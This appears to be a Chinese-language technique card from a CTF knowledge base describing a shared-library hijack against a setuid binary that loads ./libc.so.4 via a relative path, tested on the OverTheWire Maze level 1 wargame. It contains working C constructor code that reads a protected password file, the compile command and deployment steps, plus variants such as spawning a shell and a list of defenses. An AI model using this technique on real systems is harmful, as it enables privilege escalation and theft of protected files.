---
schema_version: 1
technique_id: "pwn/setuid-relative-shared-lib-hijack"
name: "setuid 程序相对路径共享库（./libc.so.4）劫持"
category: pwn
subcategory: "setuid/ld.so-hijack"
status: draft
confidence: medium
prerequisites:
  - "公开授权 wargame/自建靶场；可下载/分析 setuid 二进制"
  - "动态段 DT_NEEDED 含相对路径共享库（如 ./libc.so.4），且程序可从攻击者可控 cwd 启动"
  - "可编译/生成同架构共享库；cwd 可写"
tools: ["readelf", "objdump", "gcc -m32", "sshpass", "python3"]
verified_on: "2026-12-21"
last_reviewed: ""
source_sessions:
  - "20261221-overthewire-pwn-maze1-relative-libc-hijack"
references:
  - "https://overthewire.org/wargames/maze/"
tags: [pwn, setuid, ld.so, shared-library, relative-path, overthewire, maze]
---

# 技巧：setuid 程序相对路径共享库（./libc.so.4）劫持

## 1. 一句话说明

若 setuid 二进制的 `DT_NEEDED` 含 `./libc.so.4` 这类相对路径，可在可写目录放入自定义共享库并 `cd` 进去运行目标；动态链接器会以当前目录解析并加载，库的 `DT_INIT`/构造函数在 setuid 有效 UID 下执行，直接读受保护文件。

## 2. 适用与失效条件

| 维度 | 内容 |
|---|---|
| 适用信号 | `readelf -d` 显示 `NEEDED ./libc.so.4` 等相对路径；程序在受限目录但可从别处按绝对路径执行；cwd 可写 |
| 前提 | 授权公开 wargame/自建靶场；可编译 32/64 位共享库（`gcc -m32 -shared -nostdlib -fPIC`）；安全加载器未阻止 cwd 相对加载 |
| 失效/不适用 | 绝对路径 RUNPATH、`no-new-privs`、动态加载器安全策略（忽略不可信相对库）、cwd 不可控、架构/ABI 不匹配 |
| 常见误判 | 只改 `LD_PRELOAD`/`LD_LIBRARY_PATH`（对 setuid 常被忽略）而不利用相对 NEEDED；输出解析忽略构造函数在 `main` 之前写 stdout，导致把自己程序的 `Hello World!` 拼进密码 |

## 3. 侦察与确认

1. `file`/`checksec`/`readelf -d` 找 `NEEDED` 与 `RPATH/RUNPATH`；
2. 确认程序是否只能用绝对路径从别处运行，cwd 是否可写（如 `/tmp/...`）；
3. `objdump -d` 看 main 是否只是占位（真正逻辑在库加载阶段）；
4. 测试自定义 .so 是否被加载（构造器向 stdout 写标记）。

## 4. 步骤（最小可复现）

1. 写 32 位 C 构造器（无 libc 头依赖，外部符号由 libc.so.6 解析或用 syscall）：
   ```c
   extern int open(const char *, int, ...);
   extern long read(int, void *, unsigned long);
   extern long write(int, const void *, unsigned long);
   void myinit(void) {
       char buf[64];
       int fd = open("/etc/maze_pass/maze2", 0);
       if (fd >= 0) { long n = read(fd, buf, sizeof(buf)); if (n > 0) write(1, buf, n); }
   }
   ```
2. 编译：`gcc -m32 -shared -nostdlib -fPIC -Wl,-init,myinit libc_so4.c -o libc.so.4`；`readelf -d` 确认存在 `INIT`。
3. 投递到游戏服务器可写目录（base64 管道），`cd` 到该目录运行 `/maze/maze1`；
4. 输出解析：constructor 输出在 `main` 的 `puts` 之前；按程序的固定字符串（如 `Hello World!`）切分后再 trim，计算 SHA-256，并登录验证下一关。

## 5. 验证方法

- 成功：目标程序输出受保护文件内容（本关 `secret_len=10`），用结果密码登录下一关成功（`uid=15002(maze2)`）。
- 失败典型：加载器仍用系统库（无输出/正常 Hello World）、`GLIBC` 符号解析失败、架构错误 `wrong ELF class`。
- 证据强度：OverTheWire Maze level 1 公开 wargame 实测（自检无独立验证员）。

## 6. 变体与边界

- 变体：`DT_INIT_ARRAY` 构造器、覆盖程序实际调用的 `puts` 符号、加载时直接 execve shell/写文件；
- 防护：绝对 RPATH、避免相对 NEEDED、`no-new-privs`、`AT_SECURE` 下加载器策略、只读 cwd ；
- 合规：仅用于公开授权 wargame/自建教学靶场。

## 7. 证据

- `verified_on`：2026-12-21
- 来源会话：`20261221-overthewire-pwn-maze1-relative-libc-hijack`
- 关键数据：`secret_len=10`；`flag_sha256=04393b43bde822193833587b664d888664cedf67d054672784d995dcc86df77b`；登录 `maze2` 返回 `uid=15002(maze2)`。
- 本地二进制：`memory/data/raw/train/pwn/overthewire-maze-1/{maze1,libc.so.4}`（gitignored）。

## 8. 相关条目与变更记录

- 相关经验：`EXP-20261221-overthewire-maze1-relative-libc`
- 相关技巧：`pwn/setuid-toctou-access-open-race`
- 变更：2026-12-21 初稿（lead，OverTheWire Maze1）
